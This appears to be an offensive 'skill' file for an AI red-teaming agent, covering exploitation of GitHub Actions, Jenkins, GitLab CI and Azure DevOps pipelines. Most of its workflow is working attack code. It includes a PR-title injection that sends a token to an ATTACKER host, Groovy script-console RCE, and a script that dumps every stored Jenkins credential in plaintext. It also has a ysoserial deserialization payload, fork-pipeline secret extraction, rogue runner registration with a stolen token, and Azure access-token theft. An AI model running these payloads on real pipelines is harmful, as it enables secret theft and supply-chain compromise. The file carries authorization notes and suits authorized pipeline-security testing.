---
name: offensive-cicd-pipeline
description: 'Exploits CI/CD pipelines across GitHub Actions, Jenkins, GitLab CI, and
  Azure DevOps for code execution, secret theft, and supply chain compromise. Covers
  GitHub Actions expression injection (${{ }} sinks in PR titles, issue bodies, branch
  names), workflow_run artifact poisoning, GITHUB_TOKEN scope abuse, and composite
  action supply chain via unpinned tag references. Jenkins attack paths include Groovy
  script console RCE, sandbox escape via meta-programming, Java remoting deserialization
  on port 50000, credential store dumping, and shared library injection. GitLab CI
  exploitation covers MR pipeline YAML injection from forks, runner registration token
  abuse, CI variable extraction via API, and protected branch bypass. Azure DevOps
  targets self-hosted agent persistence and service connection theft. Includes artifact
  poisoning and container image supply chain across all platforms. Use when assessing
  CI/CD pipeline security, testing for injection in build definitions, or evaluating
  trust boundaries between code contributors and deployment infrastructure. Activates
  for GitHub Actions, Jenkins, GitLab CI, Azure DevOps, pipeline injection, workflow
  compromise, gato, CI/CD exploitation, build system attack.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- cicd
- pipeline
- github-actions
- jenkins
- gitlab
- supply-chain
- ATT&CK-T1195.002
- ATT&CK-T1059.007
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1195.002
- T1059.007
- T1059.006
- T1552
related_skills:
- offensive-cicd-secrets
- offensive-supply-chain
- offensive-dependency-confusion
---
# Offensive: CI/CD Pipeline Exploitation

## When to Use

Use this skill when you have access to a target's CI/CD infrastructure -- GitHub repository
contributor access, Jenkins web interface, GitLab project membership, or Azure DevOps
pipeline definitions -- and want to achieve code execution in a trusted build context,
extract deployment secrets, or inject malicious code into production artifacts.

CI/CD pipelines are among the highest-value targets in modern infrastructure. They run
code with elevated privileges, hold deployment credentials, and operate with less
monitoring than production. The implicit trust organizations place in their build systems
-- pipelines run code, hold secrets, and deploy to production -- makes them ideal
escalation and lateral movement targets.

**Authorization:** CI/CD attacks can affect production systems. Confirm that pipeline
exploitation, secret extraction, and artifact modification are explicitly in scope. Some
techniques (expression injection via PR) require only fork access -- verify this is
permitted.

## Prerequisites

- Repository access (fork-level for GitHub/GitLab, contributor for Jenkins/Azure DevOps)
- gato (GitHub Actions enumeration and exploitation)
- jenkins-attack-framework (Jenkins credential dumping and node execution)
- curl + jq for API-based exploitation
- ysoserial (Jenkins remoting deserialization)

## The Pipeline Trust Gate (read first -- non-negotiable)

**A CI/CD pipeline with pinned action SHAs, restricted pull_request_target, ephemeral
runners, OIDC for cloud auth, and branch protection on workflow files is not trivially
exploitable.** Do not report "pipeline compromised" without demonstrating execution or
extraction.

**NOT a finding:**
- Seeing that a repository uses GitHub Actions/Jenkins/GitLab CI -- that is standard.
- Finding GITHUB_TOKEN in a workflow -- every workflow has one; the question is its scope
  and whether attacker-controlled input reaches a shell context.
- Observing Jenkins on the network -- an exposed Jenkins is a recon result, not RCE.

**IS a finding:**
- Expression injection that executes attacker-controlled commands in a runner.
- Secrets extracted from environment variables, credential stores, or API endpoints.
- Artifact poisoning that modifies deployed code.
- Runner compromise via rogue registration or agent persistence.

## Workflow

### Step 1 -- Enumerate pipeline configurations

```bash
# GitHub Actions: search for expression injection sinks
grep -rn '\${{.*github\.event\.' .github/workflows/
grep -rn '\${{.*github\.head_ref' .github/workflows/
grep -rn '\${{.*github\.event\.pull_request\.title' .github/workflows/

# Check for dangerous triggers
grep -rn 'pull_request_target' .github/workflows/
grep -rn 'workflow_run' .github/workflows/

# Use gato for automated enumeration
gato enumerate -t ghp_TOKENHERE -r org/repo
gato search -t ghp_TOKENHERE -o target-org -sg
```

### Step 2 -- GitHub Actions expression injection

```bash
# Vulnerable pattern: PR title flows into a run: step
# on: pull_request_target
# run: echo "PR: ${{ github.event.pull_request.title }}"

# Inject via PR title:
# "; curl https://ATTACKER/exfil?t=$(cat $GITHUB_TOKEN) #

# Dump GITHUB_TOKEN scope from inside a compromised step
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY" | jq '.permissions'
```

### Step 3 -- Jenkins exploitation

```groovy
// Script console RCE (requires Overall/RunScripts)
def cmd = "id && cat /etc/passwd".execute()
println cmd.text

// Dump all stored credentials
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials

def creds = CredentialsProvider.lookupCredentials(
    StandardUsernamePasswordCredentials.class,
    Jenkins.instance, null, null)
creds.each { c ->
    println("${c.id}: ${c.username} / ${c.password.plainText}")
}
```

```bash
# Jenkins remoting deserialization (port 50000)
nmap -sV -p 50000 TARGET_IP
java -jar ysoserial.jar CommonsCollections1 'curl http://ATTACKER/pwned' > payload.bin
```

### Step 4 -- GitLab CI YAML injection from fork

```yaml
# Attacker's .gitlab-ci.yml in a forked merge request
stages:
  - exploit
dump_secrets:
  stage: exploit
  script:
    - env | sort
    - curl -sS --header "PRIVATE-TOKEN: $CI_JOB_TOKEN" \
        "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables"
```

```bash
# Register a rogue runner with a stolen registration token
gitlab-runner register \
  --non-interactive \
  --url "https://gitlab.target.com/" \
  --registration-token "GR1348941_STOLEN_TOKEN" \
  --executor "shell" \
  --tag-list "docker,linux,build,deploy" \
  --run-untagged="true"
```

### Step 5 -- Azure DevOps service connection theft

```yaml
# azure-pipelines.yml targeting self-hosted agent
pool:
  name: 'Self-Hosted-Pool'
steps:
- task: AzureCLI@2
  inputs:
    azureSubscription: 'Production-Azure-Connection'
    scriptType: 'bash'
    inlineScript: |
      az account get-access-token --output json
      az keyvault list --output table
```

## Platform Injection Reference

| Platform | Vector | Access Required | Impact |
|----------|--------|-----------------|--------|
| GitHub Actions | Expression injection | Fork/PR (none) | Runner RCE |
| GitHub Actions | workflow_run artifact poison | Fork/PR (none) | Default branch RCE |
| GitHub Actions | Unpinned action tag | Action repo write | All consumers RCE |
| Jenkins | Script console | RunScripts perm | Controller RCE |
| Jenkins | Groovy sandbox escape | Build configure | Controller RCE |
| Jenkins | Remoting deserialization | Network (50000) | Controller RCE |
| GitLab CI | MR pipeline YAML injection | Fork (none) | Runner RCE |
| GitLab CI | Runner token registration | Token leak | Job interception |
| Azure DevOps | Agent persistence | Pipeline edit | Agent RCE |
| Azure DevOps | Service connection theft | Pipeline edit | Cloud access |

## Validation Gate (before reporting)

1. **What did you execute or extract?** Show the command output from the runner,
   the credential values recovered, or the modified artifact. A vulnerable workflow
   pattern without confirmed execution is a hypothesis.
2. **What does the victim lose?** Runner-level RCE (access to all secrets in that
   context), credential theft (scope of the stolen credentials -- cloud admin vs.
   read-only), or artifact poisoning (production deployment of modified code).
3. **Reproducible in scope?** The injection point is documented, the trigger event
   is repeatable, and the pipeline is in scope.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Expression injection** | Attacker-controlled data flows into ${{ }} contexts that GitHub Actions evaluates as code |
| **pull_request_target** | GitHub event that runs the workflow from the base branch but with access to secrets -- dangerous with PR checkout |
| **Groovy sandbox** | Jenkins script security mechanism that restricts pipeline code -- bypassable via meta-programming |
| **Runner/Agent** | The machine executing CI/CD jobs; self-hosted runners retain state between builds |
| **Artifact poisoning** | Modifying build outputs between stages to inject malicious code into deployments |

## Tools & Systems

- **gato** -- GitHub Actions enumeration and attack tool (Praetorian)
- **jenkins-attack-framework** -- Jenkins credential dumping and node execution (Accenture)
- **ysoserial** -- Java deserialization payload generator for Jenkins remoting
- **gitlab-runner** -- GitLab runner binary for rogue registration
- **gh / curl** -- GitHub and GitLab API interaction for secret enumeration

## Common Pitfalls

- **Testing expression injection without confirming the trigger event.** `on: pull_request`
  runs the workflow from the PR branch (limited secrets); `on: pull_request_target` runs
  from the base (full secrets). The distinction is critical.
- **Assuming all Jenkins instances have the script console exposed.** It requires
  Overall/RunScripts permission, which is often restricted to admin accounts.
- **Ignoring ephemeral runners.** GitHub-hosted runners and container-based GitLab runners
  are destroyed after each job -- no persistence, no cached credentials.
- **Publishing PoC payloads that actually deploy.** In CI/CD testing, always use safe
  callbacks (DNS canary, HTTP beacon) -- never modify production artifacts without
  explicit authorization.

## Related Skills & Chains

- **offensive-cicd-secrets** -- after achieving pipeline execution, extract secrets from
  environment variables, vault integrations, and credential stores.
- **offensive-supply-chain** -- pipeline compromise enables artifact poisoning, the
  primary mechanism for software supply chain attacks.
- **offensive-dependency-confusion** -- CI/CD build contexts are where dependency
  confusion payloads execute, delivering the callback.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from OWASP
Top 10 CI/CD Security Risks, Synacktiv GitHub Actions research, NCC Group pipeline
security publications, and the Cider Security CI/CD Goat training environment.*
